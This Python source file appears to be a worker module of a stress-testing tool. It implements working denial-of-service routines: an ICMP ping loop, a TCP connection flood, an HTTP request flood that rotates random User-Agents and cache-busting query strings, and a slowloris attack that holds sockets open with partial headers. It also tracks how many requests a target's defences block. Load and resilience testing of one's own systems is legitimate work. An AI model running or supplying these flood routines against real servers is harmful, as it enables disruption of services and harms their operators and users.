import platform
import random
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request

from tester.platform_utils import detect_platform_os, get_random_user_agent, resolve_http_target


class WorkerState:
    def __init__(self, node_id=1, role="L7_REQUEST_FLOOD", target_ip="127.0.0.1", target_port=80, api_port=5001, target_url="", telemetry_url=""):
        self.node_id = node_id
        self.role = role
        self.target_ip = target_ip
        self.target_port = target_port
        self.target_url = target_url
        self.telemetry_url = telemetry_url
        self.api_port = api_port
        self.is_attacking = False
        self.total_requests = 0
        self.successful_requests = 0
        self.blocked_requests = 0
        self.error_requests = 0
        self.last_latency_ms = 0.0
        self.start_time = None
        self.stop_event = threading.Event()
        self.lock = threading.Lock()

    def reset_stats(self):
        with self.lock:
            self.total_requests = 0
            self.successful_requests = 0
            self.blocked_requests = 0
            self.error_requests = 0
            self.last_latency_ms = 0.0
            self.start_time = time.time()

    def to_dict(self):
        with self.lock:
            elapsed = round(time.time() - self.start_time, 1) if self.start_time and self.is_attacking else 0.0
            rps = round(self.total_requests / max(0.1, elapsed), 1) if elapsed > 0 else 0.0
            sla = round((self.successful_requests / max(1, self.total_requests)) * 100, 2)
            return {
                "node_id": self.node_id,
                "role": self.role,
                "target_ip": self.target_ip,
                "target_port": self.target_port,
                "api_port": self.api_port,
                "os": detect_platform_os(),
                "hostname": platform.node(),
                "is_attacking": self.is_attacking,
                "elapsed_sec": elapsed,
                "total_requests": self.total_requests,
                "successful_requests": self.successful_requests,
                "blocked_requests": self.blocked_requests,
                "error_requests": self.error_requests,
                "current_rps": rps,
                "sla_percent": sla,
                "last_latency_ms": round(self.last_latency_ms, 2)
            }


def worker_l3_icmp(state: WorkerState, target_ip, duration):
    deadline = time.time() + duration
    is_win = sys.platform == "win32"
    while not state.stop_event.is_set() and time.time() < deadline:
        try:
            t0 = time.time()
            cmd = ["ping", "-n", "1", "-w", "300", target_ip] if is_win else ["ping", "-c", "1", "-W", "1", target_ip]
            res = subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            lat = (time.time() - t0) * 1000
            with state.lock:
                state.total_requests += 1
                state.last_latency_ms = lat
                if res.returncode == 0:
                    state.successful_requests += 1
                else:
                    state.blocked_requests += 1
            time.sleep(0.01)
        except Exception:
            with state.lock:
                state.error_requests += 1
            time.sleep(0.1)


def worker_l4_tcp_syn(state: WorkerState, target_ip, target_port, duration):
    deadline = time.time() + duration
    while not state.stop_event.is_set() and time.time() < deadline:
        s = None
        try:
            t0 = time.time()
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            res = s.connect_ex((target_ip, target_port))
            lat = (time.time() - t0) * 1000
            with state.lock:
                state.total_requests += 1
                state.last_latency_ms = lat
                if res == 0:
                    state.successful_requests += 1
                else:
                    state.blocked_requests += 1
            s.close()
            time.sleep(0.005)
        except Exception:
            with state.lock:
                state.blocked_requests += 1
            if s:
                try:
                    s.close()
                except Exception:
                    pass
            time.sleep(0.05)


def worker_l7_http_flood(state: WorkerState, target_ip, target_port, duration):
    url, is_cloud_url, _ = resolve_http_target(target_ip, target_port, state.target_url)
    sep = "&" if "?" in url else "?"
    sleep_sec = 0.18 if is_cloud_url else 0.002
    req_timeout = 5.0 if is_cloud_url else 1.8
    deadline = time.time() + duration
    while not state.stop_event.is_set() and time.time() < deadline:
        try:
            req = urllib.request.Request(
                f"{url}{sep}stress={random.randint(10000, 99999)}",
                headers={"User-Agent": get_random_user_agent(), "Accept": "*/*", "Connection": "close" if is_cloud_url else "keep-alive"}
            )
            t0 = time.time()
            with urllib.request.urlopen(req, timeout=req_timeout) as resp:
                lat = (time.time() - t0) * 1000
                code = resp.status
                with state.lock:
                    state.total_requests += 1
                    state.last_latency_ms = lat
                    if code in (429, 503, 403):
                        state.blocked_requests += 1
                    else:
                        state.successful_requests += 1
            time.sleep(sleep_sec)
        except urllib.error.HTTPError as e:
            with state.lock:
                state.total_requests += 1
                if e.code in (429, 503, 403):
                    state.blocked_requests += 1
                else:
                    state.error_requests += 1
            time.sleep(0.25 if is_cloud_url else 0.01)
        except Exception:
            with state.lock:
                state.total_requests += 1
                state.blocked_requests += 1
            time.sleep(0.25 if is_cloud_url else 0.05)


def worker_l7_slowloris(state: WorkerState, target_ip, target_port, duration):
    deadline = time.time() + duration
    sockets = []
    for _ in range(30):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((target_ip, target_port))
            s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode("utf-8"))
            s.send(f"User-Agent: {get_random_user_agent()}\r\n".encode("utf-8"))
            s.send(b"Accept-language: en-US,en,q=0.5\r\n")
            sockets.append(s)
            with state.lock:
                state.total_requests += 1
                state.successful_requests += 1
        except Exception:
            with state.lock:
                state.blocked_requests += 1

    while not state.stop_event.is_set() and time.time() < deadline:
        active = []
        for s in sockets:
            try:
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode("utf-8"))
                active.append(s)
                with state.lock:
                    state.total_requests += 1
                    state.successful_requests += 1
            except Exception:
                with state.lock:
                    state.blocked_requests += 1
                try:
                    s.close()
                except Exception:
                    pass
        sockets = active
        time.sleep(2.0)

    for s in sockets:
        try:
            s.close()
        except Exception:
            pass


def worker_probe_monitor(state: WorkerState, target_ip, target_port, duration):
    url, is_cloud_url, _ = resolve_http_target(target_ip, target_port, state.target_url)
    deadline = time.time() + duration
    while not state.stop_event.is_set() and time.time() < deadline:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "ServerPulse-SLA-Probe/2.0 (Legitimate-User)"})
            t0 = time.time()
            with urllib.request.urlopen(req, timeout=5.0 if is_cloud_url else 3.0) as resp:
                lat = (time.time() - t0) * 1000
                with state.lock:
                    state.total_requests += 1
                    state.last_latency_ms = lat
                    if resp.status == 200:
                        state.successful_requests += 1
                    else:
                        state.error_requests += 1
        except Exception:
            with state.lock:
                state.total_requests += 1
                state.blocked_requests += 1
        time.sleep(1.0)
